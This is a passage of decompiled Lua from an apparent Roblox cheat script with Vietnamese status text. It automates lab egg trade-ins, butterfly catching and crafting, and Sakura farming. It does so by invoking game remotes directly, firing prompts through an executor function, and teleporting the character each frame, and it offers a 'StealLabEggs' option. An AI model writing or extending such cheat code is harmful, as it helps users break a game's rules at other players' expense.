			end
		end

		if v19 then
			v7[v19.Uid] = true
			tbl30[v19.Uid] = true
			table.insert(tbl27, v19.Uid)
		else
			tbl29[tostring(v15)] = true
		end
	end

	local v15

	if #requirements > 0 then
		if next(tbl29) then
			v15 = nil
		else
			v15 = tbl27
		end
	else
		v15 = nil
		return v15, tbl29, tbl30
	end

	return v15, tbl29, tbl30
end

tbl17.Lab.Absent = function(arg)
	local tbl26 = {}
	local v, v2, v3 = pairs(tbl17.Eggs())

	for _, v6 in v, v2, v3 do
		local flag = v6.State == "Slot"
		local flag2, v7, v8, v9, v10

		if flag then
			flag2 = flag
		else
			flag2 = v6.State == "Dropped"
		end

		if flag2 then
			tbl26[tostring(v6.AssetCategory)] = true
		end
	end

	for k in pairs(arg) do
		if tbl26[k] then
			continue
		end
		return true
	end

	return false
end

tbl17.Lab.Run = function()
	local lab = tbl17.Lab
	local AskState, v = tbl3.Invoke("RF/ScrambleTradeIn/AskState", 5)

	if AskState then
		local v2 = v

		if type(v2) ~= "table" then
			return
		end

		if v2.Unlocked == true then
			if v2.PendingReward ~= nil and v2.PendingReward ~= false then
				tbl3.Invoke("RF/ScrambleTradeIn/AskFinishReveal", 5)
				tbl17.Text.Lab = "Đã nhận phần thưởng lab"
				return
			end

			local v3, v4, v5 = lab.Plan(v2)
			local str = table.concat(v2.Requirements or {}, " + ")
			local str2 = tostring(v2.BannerDisplayName or v2.BannerId or "Lab")
			local str3 = string.format(
				"\nBảo hiểm %d/%d • đã đổi %d",
				tonumber(v2.PityCount) or 0,
				tonumber(v2.PityThreshold) or 100,
				lab.Traded
			)
			local tbl26 = {}
			lab.Keep = v5
			local v6, v7, v8, missing

			if tbl.StealLabEggs then
				local v9 = v4
				v6 = str3
				v7 = tbl26
				v8 = v9
				missing = v8 or {}
			else
				local v9 = v4
				v6 = str3
				v7 = tbl26
				v8 = v9
				missing = {}
			end

			lab.Missing = missing
			local v9, v10, v11 = pairs(v8)
			local v12 = v6
			local v13 = v7
			local v14 = v8
			local v15 = v12
			local v16 = v13

			for k in v9, v10, v11 do
				table.insert(v16, k)
			end

			if v3 then
				local v17 = v3
				local v18 = v15

				if tbl.AutoLab then
					local AskTradeIn, v19, v20 = tbl3.Invoke("RF/ScrambleTradeIn/AskTradeIn", 6, v17)
					local v21, v22

					if AskTradeIn then
						local v23 = v18
						v21 = v20
						local v24 = v19

						if v24 == true then
							lab.Traded = lab.Traded + 1
							lab.Keep = {}
							task.wait(1)
							tbl3.Invoke("RF/ScrambleTradeIn/AskFinishReveal", 5)
							tbl17.Text.Lab = "Đã đổi " .. str .. ", nhận trứng lab" .. v23
							tbl17.Alert("Phòng lab", "Đã đổi " .. str)
							return
						end

						v22 = v24
					else
						v22 = v19
						v21 = v20
					end

					local text = tbl17.Text
					local v23 = tostring
					local v24 = v21
					local v25, v26, v27

					if v24 then
						v25 = text
						v26 = v23
						v27 = v24
					else
						local v28 = v22
						v25 = text
						v26 = v23
						v27 = v28
					end

					v25.Lab = "Lab từ chối: " .. v26(v27)
					return
				end

				tbl17.Text.Lab = str2 .. ": đủ 3 trứng, bật Tự đổi lab để đổi" .. v18
				return
			end

			local v17 = v14
			tbl17.Text.Lab = str2 .. ": " .. str .. "\nCòn thiếu: " .. table.concat(v16, ", ") .. v15

			if tbl.LabReroll then
				local num = tonumber(v2.FreeRefreshesRemaining)

				if num then
					local v18 = v17

					if num > 0 and lab.Absent(v18) then
						tbl3.Invoke("RF/ScrambleTradeIn/AskRefresh", 5)
						tbl17.Text.Lab =
							"Trứng công thức không có trên bản đồ, đã đổi công thức miễn phí"
					end
				end
			end

			return
		end

		lab.Keep = {}
		lab.Missing = {}
		local text = tbl17.Text
		local format = tbl4.Format
		local num = tonumber(v2.UnlockSpeedPower)
		local v3, v4, n

		if num then
			v3 = text
			v4 = format
			n = num
		else
			v3 = text
			v4 = format
			n = 0
		end

		v3.Lab = "Phòng lab chưa mở, cần " .. v4(n) .. " sức mạnh tốc độ"
		return
	end
end

tbl17.Chore("Lab trade-in", 8, function()
	return tbl.AutoLab or tbl.LabReroll or tbl.StealLabEggs
end, tbl17.Lab.Run)

tbl17.Butterfly.Add = function(arg)
	if type(arg) == "table" then
		if arg.Id == nil then
			return
		end
		tbl17.Butterfly.Flights[arg.Id] = arg
		return
	end
end

tbl3.On("RE/Butterflies/Spawned", tbl17.Butterfly.Add)
tbl3.On("RE/Butterflies/Escaped", tbl17.Butterfly.Add)

tbl3.On("RE/Butterflies/Removed", function(arg)
	tbl17.Butterfly.Flights[arg] = nil
end)

tbl17.Butterfly.Scheduled = function()
	if tbl17.Ends("ButterflyBloom") then
		return true
	end

	if not tbl4.Flag("ButterflyFlags", "Enabled", false) then
		return false
	end

	local n = tonumber(tbl4.Flag("ButterflyFlags", "IntervalSeconds", 1800)) or 1800
	local n2 = tonumber(tbl4.Flag("ButterflyFlags", "OffsetSeconds", 900)) or 900
	local n3 = tonumber(tbl4.Flag("ButterflyFlags", "DurationSeconds", 300)) or 300
	tbl17.Butterfly.Next = n - (Workspace:GetServerTimeNow() - n2) % n
	return (Workspace:GetServerTimeNow() - n2) % n < n3
end

tbl17.Butterfly.Net = function(arg)
	return arg:GetAttribute("ButterflyNet") == true
end

tbl17.Butterfly.Counts = function()
	local butterflies = tbl5.Get().Butterflies
	local counts

	if type(butterflies) == "table" then
		if type(butterflies.Counts) == "table" then
			counts = butterflies.Counts or {}
		else
			counts = {}
			return counts
		end
	else
		counts = {}
		return counts
	end

	return counts
end

tbl17.Butterfly.Recipe = function()
	local ButterflyCatalog = tbl4.Require("Shared.Modules.ButterflyCatalog")

	local ok, result = pcall(function()
		return ButterflyCatalog.EssenceRecipe()
	end)

	local tbl26

	if ok then
		tbl26 = result

		if type(tbl26) == "table" then
			tbl26 = tbl26 or {}
		else
			tbl26 = {}
			return tbl26
		end
	else
		tbl26 = {}
		return tbl26
	end

	return tbl26
end

tbl17.Butterfly.CanCraft = function(arg, arg2)
	if not tbl.ButterflyEssence then
		return false
	end

	if not next(arg2) then
		return false
	end

	local v, v2, v3 = pairs(arg2)

	for k, v6 in v, v2, v3 do
		local num = tonumber(arg[k])
		local n3, v7, v8, v9, v10

		if num then
			n3 = num
		else
			n3 = 0
		end

		local num2 = tonumber(v6)
		local huge, v11, v12, v13, v14

		if num2 then
			huge = num2
		else
			huge = math.huge
		end

		if n3 < huge then
			return false
		end
	end

	return true
end

tbl17.Butterfly.Tradeable = function(arg, arg2)
	if not tbl.ButterflyTradeUp then
		return nil
	end

	local ButterflyCatalog = tbl4.Require("Shared.Modules.ButterflyCatalog")
	local v, v2, v3 = ipairs({ "Green", "Blue", "Purple" })

	for _, v6 in v, v2, v3 do
		local ok, result = pcall(ButterflyCatalog.TradeUpCost, v6)
		local butterflyEssence = tbl.ButterflyEssence
		local v7, v8, n3, v9, v10, v11, v12

		if butterflyEssence then
			v7 = ok
			v8 = result

			local num = tonumber(arg2[v6])

			if num then
				n3 = num
			else
				n3 = 0
			end
		else
			v7 = ok
			v8 = result
			n3 = butterflyEssence
		end

		if not n3 then
			n3 = 0
		end

		if v7 then
			local v13 = v8
			local v14 = n3

			local num = tonumber(arg[v6])
			local n4, v19, v20, v21, v22

			if num then
				n4 = num
			else
				n4 = 0
			end

			local n5 = n4 - v14
			local num2 = tonumber(v13)
			local v23, huge, v24, v25, v26, v27

			if num2 then
				v23 = n5
				huge = num2
			else
				v23 = n5
				huge = math.huge
			end

			if v23 >= huge then
				return v6
			end

			continue
		end
	end

	return nil
end

tbl17.Butterfly.TreeOpen = function()
	return Players.LocalPlayer:GetAttribute("EnchantedTreeUnlocked") == true
end

tbl17.Butterfly.Anchor = function(arg)
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Machines")
	world = world and world:FindFirstChild("ButterflyStation")
	world = world and world:FindFirstChild(arg)
	return world and world:FindFirstChild("Anchor")
end

tbl17.Butterfly.Marker = function(arg)
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Build")
	world = world and world:FindFirstChild("EnchantedTreeInterior")
	return world and world:FindFirstChild(arg, true)
end

tbl17.Butterfly.WaitTree = function(arg)
	local now = os.clock()

	while Players.LocalPlayer:GetAttribute("InEnchantedTree") == true ~= arg do
		if os.clock() - now < 10 then
			task.wait(0.2)
			continue
		end
		break
	end

	task.wait(1.5)
	return Players.LocalPlayer:GetAttribute("InEnchantedTree") == true == arg
end

tbl17.Butterfly.UseAt = function(arg)
	local v = tbl17.Butterfly.Anchor(arg)

	if not v then
		return nil
	end

	local n = v.Position + Vector3.new(0, 3, 4)
	tbl7.Run(n, tbl6.WalkSpeed(), { Slack = 3, Budget = 30, Lobby = true })
	tbl7.HoldAt(CFrame.new(n), 0.4)
	return v
end

tbl17.Butterfly.Claim = function(arg)
	local proximityPrompt = arg:FindFirstChildOfClass("ProximityPrompt")
	local n = 4
	local n2 = 1
	local n3 = 0 + n2

	while true do
		if tbl17.Tool(tbl17.Butterfly.Net) then
			return
		else
			tbl17.Status("AutoButterfly", "Đang lấy vợt bắt bướm")

			if proximityPrompt then
				pcall(fireproximityprompt, proximityPrompt)
			end

			tbl3.Invoke("RF/Butterflies/AskClaimNet", 4)
			tbl7.HoldAt(CFrame.new(arg.Position + Vector3.new(0, 3, 4)), 0.6)
			if n3 + n2 <= n then
				n3 += n2
				continue
			end
			break
		end
	end
end

tbl17.Butterfly.Machine = function()
	local butterfly = tbl17.Butterfly
	local n = 30
	local n2 = 1

	local n4 = 0 + n2
	local exitTo = nil
	local v, v2, v3, v4

	while true do
		local v5 = butterfly.Counts()
		local v6 = butterfly.Recipe()
		local v7 = butterfly.CanCraft(v5, v6)
		local flag = not v7
		local v8

		if v7 then
			v8 = flag
		else
			v8 = butterfly.Tradeable(v5, v6)
		end

		local status, v9, v10, v11, v12, v13, str, v14, v15, v16, v17, v18, v19, v20, v21, useAt, v22, v23, v24, v25, v26, v27, str2, v28, v29, v30, v31, v32, v33, v34, v35, v36, v37, v38, v39, v40, v41, v42, v43, v44, v45, v46, v47, v48, v49, v50, AskCraftEssence, v51, v52, v53, v54, v55, v56, v57, v58, v59, v60, v61, AskTradeUp, v62, v63, v64, v65, v66, v67, v68, v69, v70, v71, v72, v73

		if v7 then
			status = tbl17.Status

			if v7 then
				v9 = n4
				v10 = n
				v11 = n2

				v13 = status
				str = "Đang chế tinh chất bướm"
				v14 = v9
				v15 = v10
				v16 = v11
			else
				v18 = n4
				v19 = n
				v20 = n2

				v13 = status
				str = v7
				v14 = v18
				v15 = v19
				v16 = v20
			end

			str = str or "Đang nâng cấp bướm " .. v8
			v13("AutoButterfly", str)
			useAt = butterfly.UseAt

			if v7 then
				v22 = useAt
				v23 = v14
				v24 = v15
				v25 = v16

				v27 = v23
				str2 = "MutationShrine"
				v28 = v27
				v29 = v24
				v14 = v28
				v30 = v29
				v31 = v25
				v15 = v30
				v32 = v31

				v16 = v32
			else
				v22 = useAt
				str2 = v7
			end

			if not str2 then
				v35 = v14
				v36 = v15
				v37 = v16

				v39 = v35
				str2 = "ButterflyMachine"
				v40 = v39
				v41 = v36
				v14 = v40
				v42 = v41
				v43 = v37
				v15 = v42
				v44 = v43

				v16 = v44
			end

			if not v22(str2) then
				exitTo = 1
				break
			end

			v47 = v14
			v48 = v15
			v49 = v16

			if v7 then
				AskCraftEssence, v51, v52 = tbl3.Invoke("RF/Butterflies/AskCraftEssence", 4)
				v53 = v47
				v54 = v48
				v55 = v49

				v = v51
				v2 = v52
				v57 = AskCraftEssence
				v58 = v53
				v59 = v54
				v60 = v55
			else
				AskTradeUp, v62, v63 = tbl3.Invoke("RF/Butterflies/AskTradeUp", 4, v8)
				v64 = v47
				v65 = v48
				v66 = v49

				v = v62
				v2 = v63
				v57 = AskTradeUp
				v58 = v64
				v59 = v65
				v60 = v66
			end

			if not v57 then
				exitTo = 2
				break
			end

			v68 = v
			v3 = v2
			v4 = v68
			v69 = v58
			v70 = v59
			v71 = v60

			if not v4 then
				exitTo = 3
				break
			end

			v73 = v69
			n = v70
			n2 = v71

			task.wait(0.4)

			if not (v73 + n2 <= n) then
				exitTo = 4
				break
			end

			n4 = v73 + n2
			continue
		elseif v8 then
			status = tbl17.Status

			if v7 then
				v9 = n4
				v10 = n
				v11 = n2

				v13 = status
				str = "Đang chế tinh chất bướm"
				v14 = v9
				v15 = v10
				v16 = v11
			else
				v18 = n4
				v19 = n
				v20 = n2

				v13 = status
				str = v7
				v14 = v18
				v15 = v19
				v16 = v20
			end

			str = str or "Đang nâng cấp bướm " .. v8
			v13("AutoButterfly", str)
			useAt = butterfly.UseAt

			if v7 then
				v22 = useAt
				v23 = v14
				v24 = v15
				v25 = v16

				v27 = v23
				str2 = "MutationShrine"
				v28 = v27
				v29 = v24
				v14 = v28
				v30 = v29
				v31 = v25
				v15 = v30
				v32 = v31

				v16 = v32
			else
				v22 = useAt
				str2 = v7
			end

			if not str2 then
				v35 = v14
				v36 = v15
				v37 = v16

				v39 = v35
				str2 = "ButterflyMachine"
				v40 = v39
				v41 = v36
				v14 = v40
				v42 = v41
				v43 = v37
				v15 = v42
				v44 = v43

				v16 = v44
			end

			if not v22(str2) then
				exitTo = 1
				break
			end

			v47 = v14
			v48 = v15
			v49 = v16

			if v7 then
				AskCraftEssence, v51, v52 = tbl3.Invoke("RF/Butterflies/AskCraftEssence", 4)
				v53 = v47
				v54 = v48
				v55 = v49

				v = v51
				v2 = v52
				v57 = AskCraftEssence
				v58 = v53
				v59 = v54
				v60 = v55
			else
				AskTradeUp, v62, v63 = tbl3.Invoke("RF/Butterflies/AskTradeUp", 4, v8)
				v64 = v47
				v65 = v48
				v66 = v49

				v = v62
				v2 = v63
				v57 = AskTradeUp
				v58 = v64
				v59 = v65
				v60 = v66
			end

			if not v57 then
				exitTo = 2
				break
			end

			v68 = v
			v3 = v2
			v4 = v68
			v69 = v58
			v70 = v59
			v71 = v60

			if not v4 then
				exitTo = 3
				break
			end

			v73 = v69
			n = v70
			n2 = v71

			task.wait(0.4)

			if not (v73 + n2 <= n) then
				exitTo = 4
				break
			end

			n4 = v73 + n2
			continue
		end

		break
	end

	if exitTo == 1 then
		return
	end

	if exitTo ~= 2 then
		if exitTo ~= 3 then
			if exitTo == 4 then
				return
			end
			return
		end

		local v5 = v3
		v = v4
		v2 = v5
	end

	local v5 = tostring
	local v6

	if v2 then
		v = v2
		v6 = v5
	else
		v6 = v5
	end

	butterfly.Note = v6(v)
end

tbl17.Butterfly.Inside = function()
	local butterfly = tbl17.Butterfly

	if Players.LocalPlayer:GetAttribute("InEnchantedTree") ~= true then
		local EnchantedTreePrompt = butterfly.Marker("EnchantedTreePrompt")
		local parent = EnchantedTreePrompt and EnchantedTreePrompt.Parent and tbl17.Spot(EnchantedTreePrompt.Parent)
		if not parent then
			return false
		end
		tbl17.Status("AutoButterfly", "Đang vào Cây phép")
		if tbl7.GoTo(parent + Vector3.new(0, 3, -6), nil, { Slack = 4, Budget = 60 }) ~= "arrived" then
			return false
		end
		pcall(fireproximityprompt, EnchantedTreePrompt)
		if not butterfly.WaitTree(true) then
			return false
		end
	end

	local NetStand = butterfly.Anchor("NetStand")

	if NetStand and not tbl17.Tool(butterfly.Net) and butterfly.UseAt("NetStand") then
		butterfly.Claim(NetStand)
	end

	butterfly.Machine()
	local ExitTrigger = butterfly.Marker("ExitTrigger")

	if ExitTrigger and ExitTrigger:IsA("BasePart") then
		tbl17.Status("AutoButterfly", "Đang ra khỏi Cây phép")
		tbl7.Run(ExitTrigger.Position, tbl6.WalkSpeed(), { Slack = 2, Budget = 30, Lobby = true })
		butterfly.WaitTree(false)
	end

	return true
end

tbl17.Butterfly.Visit = function()
	local butterfly = tbl17.Butterfly
	local NetStand = butterfly.Anchor("NetStand")
	local v = tbl6.Root()

	if NetStand then
		if not v then
			return
		end

		if butterfly.TreeOpen() then
			butterfly.Inside()
			return
		end
		tbl7.Swap()
		local n = v.Position + Vector3.new(0, 3, 0)
		local n2 = NetStand.Position + Vector3.new(0, 3, 4)
		tbl17.Status("AutoButterfly", "Đang lên trạm bướm")
		tbl7.Hop(tbl7.Path(n, n2, 350), 0.1)
		tbl7.HoldAt(CFrame.new(n2), 0.5)
		butterfly.Claim(NetStand)
		tbl17.Status("AutoButterfly", "Đang quay xuống")
		tbl7.Hop(tbl7.Path(n2, n, 350), 0.1)
		return
	end
end

tbl17.Butterfly.At = function(arg, arg2)
	local ok, result = pcall(tbl4.Require("Shared.Modules.ButterflyCatalog").PositionAt, arg, arg2)
	local v

	if ok then
		v = result

		if typeof(v) == "Vector3" then
			v = v or nil
		else
			v = nil
			return v
		end
	else
		v = nil
		return v
	end

	return v
end

tbl17.Butterfly.Score = function(arg, arg2, arg3, arg4)
	local butterfly = tbl17.Butterfly
	if (butterfly.Skip[arg] or 0) > os.clock() then
		return nil
	end

	if not table.find(tbl.ButterflyTiers or {}, tostring(arg2.Tier)) then
		return nil
	end

	local v = butterfly.At(arg2, arg3)

	if not v then
		return nil
	end

	if tostring(arg2.Tier) == "Golden" then
		return 1000000 - (v - arg4.Position).Magnitude
	end
	local ok, result = pcall(tbl4.Require("Shared.Modules.ButterflyCatalog").CatchChance, tostring(arg2.Tier))
	local n

	if ok then
		n = tonumber(result) or 0.5
	else
		n = 0.5
		return n * 1000 - (v - arg4.Position).Magnitude * 2
	end

	return n * 1000 - (v - arg4.Position).Magnitude * 2
end

tbl17.Butterfly.Target = function()
	local v = tbl6.Root()

	if not v then
		return nil
	end

	local serverTimeNow = Workspace:GetServerTimeNow()
	local v2, v3, v4 = pairs(tbl17.Butterfly.Flights)
	local n = -math.huge
	local v5 = nil

	for k, v8 in v2, v3, v4 do
		local v9 = v
		local v10 = serverTimeNow
		local v11 = n
		local v12 = v5
		local v13 = v9
		local v14 = v10
		local v15 = tbl17.Butterfly.Score(k, v8, v14, v13)

		if v15 then
			local v16 = v12
			local v17 = v11

			v = v13
			serverTimeNow = v14
			local v21 = v16
			local v22 = v15
			local v23 = v17

			if v22 > v23 then
				n = v22
				v5 = k
			else
				local v28 = v21
				n = v23
				v5 = v28
			end
		else
			local v16 = v11
			local v17 = v12
			v = v13
			serverTimeNow = v14
			n = v16
			v5 = v17
		end
	end

	return v5
end

tbl17.Butterfly.Chase = function(D, j)
	local Y, N, o = tbl17.Butterfly, tbl6.Ping(), os.clock()
	while os.clock() - o < j do
		local V = Y.Flights[D]
		local D, j = V and Y.At(V, Workspace:GetServerTimeNow() + N), tbl6.Root()
		if D then
			if not j then
				return false
			end
		else
			return false
		end
		j.CFrame = CFrame.new(D + Vector3.new(0, -1.5, 0))
		j.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
		RunService.Heartbeat:Wait()
	end
	return true
end

tbl17.Butterfly.Catch = function()
	local butterfly = tbl17.Butterfly
	local v = tbl17.Tool(butterfly.Net)
	local v2 = butterfly.Target()

	if v2 then
		local v3 = butterfly
		local v4 = v
		local v5 = v3
		local v6 = v5.Flights[v2]
		local v7 = tbl6.Root()
		local v8, v9, v10

		if v6 then
			local v11 = v5
			v8 = v7
			v9 = v11
			v10 = v9.At(v6, Workspace:GetServerTimeNow())
		else
			local v11 = v5
			v8 = v7
			v9 = v11
			v10 = v6
		end

		if not v4 then
			return "net"
		end

		if not v10 then
			return "idle"
		end

		if not v8 then
			return "idle"
		end

		tbl17.Equip(v4)
		local v11, v12

		if (v8.Position - v10).Magnitude > 60 then
			local v13 = v4
			v11 = v9
			v12 = v13
			tbl17.Status("AutoButterfly", "Đang chạy tới vườn bướm")
			tbl7.GoTo(v10, nil, { Slack = 20, Budget = 60 })
		else
			local v13 = v4
			v11 = v9
			v12 = v13
		end

		local str = " • đã bắt " .. v11.Caught
		tbl17.Status("AutoButterfly", "Đang bắt bướm " .. tostring(v6.Tier) .. str)
		local n = tonumber(tbl4.Flag("ButterflyFlags", "SwingCooldownSeconds", 0.45)) or 0.45
		local swungAt = v11.SwungAt

		if not v11.Chase(v2, math.max(0.1, n + 0.05 - os.clock() - swungAt)) then
			return
		end

		pcall(v12.Activate, v12)
		v11.SwungAt = os.clock()
		local AskSwing, v13 = tbl3.Invoke("RF/Butterflies/AskSwing", 3, v2)

		if not AskSwing then
			return
		end

		local v14 = v6
		local v15 = v13

		if v15 == "Caught" then
			v11.Caught = v11.Caught + 1
			v11.Flights[v2] = nil
		elseif v15 == "Gone" then
			v11.Flights[v2] = nil
		elseif v15 == "Escaped" then
			local skip = v11.Skip
			local now = os.clock()
			local num = tonumber(v14.FleeSeconds)
			local v16, v17, n2

			if num then
				v16 = skip
				v17 = now
				n2 = num
			else
				v16 = skip
				v17 = now
				n2 = 1.4
			end

			v16[v2] = v17 + n2 + 0.1
		else
			v11.Skip[v2] = os.clock() + 0.5
		end

		return
	end

	tbl17.Status("AutoButterfly", "Chờ bướm loại đã chọn xuất hiện")
	return "idle"
end

tbl17.Butterfly.Run = function()
	local butterfly = tbl17.Butterfly

	if tbl17.Prepare() then
		if butterfly.WantMachine and butterfly.TreeOpen() and os.clock() - (butterfly.MachineAt or -math.huge) > 90 then
			butterfly.MachineAt = os.clock()
			butterfly.Inside()
		end

		if not butterfly.Live then
			return
		end

		if not tbl17.Tool(butterfly.Net) then
			butterfly.Visit()
		end

		if tbl17.Tool(butterfly.Net) then
			tbl7.Swap()
			local now = os.clock()

			while tbl17.Want("AutoButterfly") do
				local v = butterfly
				local v2 = now
				local v3 = v

				if v3.Live then
					local v4 = v2
					local v5 = v3
					local v6 = v4

					if tbl6.Alive() then
						if os.clock() - v6 < 50 then
							local v7 = v5
							local v8 = v6
							local v9 = v7
							if v9.Catch() then
								tbl17.Pause(5, "Bướm: chờ loại đã chọn")
								return
							end
							local v10 = v8
							butterfly = v9
							now = v10
							RunService.Heartbeat:Wait()
							continue
						end

						break
					end

					break
				end

				break
			end

			return
		end

		tbl17.Status("AutoButterfly", "Không lấy được vợt, thử lại sau")
		task.wait(3)
		return
	end
end

tbl17.Butterfly.Refresh = function()
	local butterfly = tbl17.Butterfly
	local v = butterfly.Scheduled()
	local n = tonumber(tbl4.Flag("ButterflyFlags", "LifetimeSeconds", 75)) or 75
	local n2 = Workspace:GetServerTimeNow() - n + 5

	if not v then
		butterfly.Flights = {}
	end

	local v2, v3, v4 = pairs(butterfly.Flights)

	for k, v7 in v2, v3, v4 do
		local num = tonumber(v7.Born)
		local n5, v8, v9, v10, v11

		if num then
			n5 = num
		else
			n5 = 0
		end

		if n5 < n2 then
			butterfly.Flights[k] = nil
		end
	end

	if v and not next(butterfly.Flights) and tbl2.Every("ButterflySwarm", 10) then
		local AskSwarm, v7 = tbl3.Invoke("RF/Butterflies/AskSwarm", 4)
		local v8 = pairs
		local v9, tbl26

		if AskSwarm then
			local v10 = v7
			local v11 = v8

			if type(v10) == "table" then
				if v10 then
					local v12 = v10
					v9 = v11
					tbl26 = v12
				else
					v9 = v11
					tbl26 = {}
				end
			else
				v9 = v11
				tbl26 = {}
			end
		else
			v9 = v8
			tbl26 = {}
		end

		for _, v10 in v9(tbl26) do
			butterfly.Add(v10)
		end
	end

	local v7 = butterfly.Counts()
	local v8 = butterfly.Recipe()
	butterfly.Live = v and next(butterfly.Flights) ~= nil
	local v9 = butterfly.TreeOpen()
	local wantMachine

	if v9 then
		wantMachine = butterfly.CanCraft(v7, v8) or butterfly.Tradeable(v7, v8) ~= nil
	else
		wantMachine = v9
	end

	butterfly.WantMachine = wantMachine
	local format = string.format
	local num = tonumber(v7.Green)
	local v10, n5

	if num then
		v10 = format
		n5 = num
	else
		v10 = format
		n5 = 0
	end

	local n6 = tonumber(v7.Blue) or 0
	local n7 = tonumber(v7.Purple) or 0
	local num2 = tonumber(v7.Golden)
	local v11, v12, v13, v14, n8

	if num2 then
		v11 = v10
		v12 = n5
		v13 = n6
		v14 = n7
		n8 = num2
	else
		v11 = v10
		v12 = n5
		v13 = n6
		v14 = n7
		n8 = 0
	end

	local v15 = v11(
		"Xanh lá %d • Xanh dương %d • Tím %d • Vàng %d • đã bắt %d",
		v12,
		v13,
		v14,
		n8,
		butterfly.Caught
	)
	local v16

	if tbl.ButterflyTradeUp then
		v16 = v15

		if butterfly.TreeOpen() then
			if butterfly.Note then
				v16 ..= "\nMáy: " .. butterfly.Note
			end
		else
			v16 ..= "\nNâng cấp / tinh chất cần mở Cây phép (nhiệm vụ Wisp)"
		end
	else
		v16 = v15

		if tbl.ButterflyEssence then
			if butterfly.TreeOpen() then
				if butterfly.Note then
					v16 ..= "\nMáy: " .. butterfly.Note
				end
			else
				v16 ..= "\nNâng cấp / tinh chất cần mở Cây phép (nhiệm vụ Wisp)"
			end
		elseif butterfly.Note then
			v16 ..= "\nMáy: " .. butterfly.Note
		end
	end

	if butterfly.Live then
		tbl17.Text.Butterfly = v16 .. "\nBướm đang nở"
		return
	end
	local n9 = tonumber(butterfly.Next) or 0
	local floor = math.floor
	tbl17.Text.Butterfly = v16
		.. string.format("\nĐợt bướm tiếp theo sau khoảng %d:%02d", math.floor(n9 / 60), floor(n9 % 60))
end

tbl17.Chore("Butterfly tracker", 3, function()
	return true
end, tbl17.Butterfly.Refresh)

tbl17.Add("Bướm", 60, "AutoButterfly", function()
	local butterfly = tbl17.Butterfly
	local flag = butterfly.WantMachine == true

	if flag then
		flag = tbl.AutoButterfly == true

		if flag then
			flag = os.clock() - (butterfly.MachineAt or -math.huge) > 90
		end
	end

	local AutoButterfly = tbl17.Want("AutoButterfly")
	local live

	if AutoButterfly then
		local v = tbl6.Alive()

		if v then
			live = butterfly.Live or flag
		else
			live = v
		end
	else
		live = AutoButterfly
	end

	return live
end, tbl17.Butterfly.Run, true)

tbl17.Sakura.Nearest = function(arg, arg2)
	local v, v2, v3 = ipairs(CollectionService:GetTagged(arg))
	local huge = math.huge
	local v4 = nil

	for _, v7 in v, v2, v3 do
		local v8 = tbl17.Sakura.Skip[v7]
		local n3, v9, v10, v11, v12

		if v8 then
			n3 = v8
		else
			n3 = 0
		end

		local parent = n3 < os.clock() and v7.Parent and tbl17.Spot(v7)
		parent = parent and (parent - arg2.Position).Magnitude

		if parent and parent < huge then
			huge = parent
			v4 = v7
		end
	end

	return v4
end

tbl17.Sakura.Reach = function(arg, arg2)
	local v = tbl6.Root()

	if not v then
		return nil
	end

	local vector = Vector3.new(v.Position.X - arg.X, 0, v.Position.Z - arg.Z)
	local unit

	if vector.Magnitude > 1 then
		unit = vector.Unit or Vector3.new(1, 0, 0)
	else
		unit = Vector3.new(1, 0, 0)
	end

	local n = arg + unit * arg2 + Vector3.new(0, 3, 0)
	if tbl7.GoTo(n, nil, { Slack = 3, Budget = 60 }) == "arrived" then
		return n
	end
	return nil
end

tbl17.Sakura.Bloom = function()
	local sakura = tbl17.Sakura
	local v = tbl17.Tool(tbl17.IsBat)
	local v2 = tbl6.Root()

	if not v2 then
		return "stop"
	end

	if v then
		tbl17.Equip(v)
		local SakuraCrystal = sakura.Nearest("SakuraCrystal", v2)

		if SakuraCrystal then
			local v3 = SakuraCrystal
			tbl17.Status("AutoGreatBloom", "Đang nhặt pha lê")
			sakura.Reach(tbl17.Spot(v3), 1)
			local AskGatherPetal, v4 = tbl3.Invoke("RF/Bloomery/AskGatherPetal", 3, v3)

			if AskGatherPetal then
				if not v4 then
					sakura.Skip[v3] = os.clock() + 3
				end
			else
				sakura.Skip[v3] = os.clock() + 3
				return
			end

			return
		end

		local SakuraBloomTree = sakura.Nearest("SakuraBloomTree", v2)

		if SakuraBloomTree then
			tbl17.Status(
				"AutoGreatBloom",
				"Đang đánh cây hoa • pha lê " .. tbl4.Format(tonumber(tbl5.Get().SakuraCrystals) or 0)
			)
			local n = 10
			local n2 = 1

			local n4 = 0 + n2

			while true do
				local parent = SakuraBloomTree.Parent
				local v3, v4, v5, v6, v7

				if parent then
					local v8 = n4
					local v9 = n
					local v10 = n2

					v3 = tbl17.Spot(SakuraBloomTree)
					v4 = v8
					v5 = v9
					v6 = v10
				else
					local v8 = n4
					local v9 = n
					local v10 = n2

					v3 = parent
					v4 = v8
					v5 = v9
					v6 = v10
				end

				if v3 then
					local v8 = sakura.Reach(v3, 5)

					if not v8 then
						return
					end

					local v9 = v4
					local v10 = v5
					local v11 = v6

					local v13 = v8
					local v14 = v9
					local v15 = v10
					local v16 = v11

					if not tbl17.Want("AutoGreatBloom") then
						return "stop"
					end

					pcall(v.Activate, v)
					tbl3.Fire("RE/Bloomery/AskStrikeTree", SakuraBloomTree)
					tbl7.HoldAt(CFrame.lookAt(v13, Vector3.new(v3.X, v13.Y, v3.Z)), 0.62)
					if #CollectionService:GetTagged("SakuraCrystal") > 0 then
						return
					end
					local v18 = v14
					n = v15
					n2 = v16

					if v18 + n2 <= n then
						n4 = v18 + n2
						continue
					end
					sakura.Skip[SakuraBloomTree] = os.clock() + 5
					return
				end

				break
			end

			return
		end

		tbl17.Status("AutoGreatBloom", "Chờ cây hoa nở")
		tbl17.Pause(5, "Great Bloom: chờ cây hoa nở")
		return "stop"
	end

	tbl17.Status("AutoGreatBloom", "Cần một cây gậy để đánh cây")
	tbl17.Pause(30, "Great Bloom: cần gậy")
	return "stop"
end

tbl17.Sakura.Run = function()
	if tbl17.Prepare() then
		local now = os.clock()

		while tbl17.Want("AutoGreatBloom") do
			if tbl17.Sakura.Live then
				if tbl6.Alive() then
					if os.clock() - now < 50 then
						if tbl17.Sakura.Bloom() then
							return
						end
						RunService.Heartbeat:Wait()
						continue
					end

					break
				end

				break
			end

			break
		end

		return
	end
end

tbl17.Sakura.Value = function(arg, arg2)
	if type(arg2) ~= "table" then
		return nil
	end

	if arg2.Placement ~= nil then
		return nil
	end

	if tbl17.Lab.Mutated(arg2) then
		return nil
	end

	if tbl17.Lab.Keep[arg] then
		return nil
	end
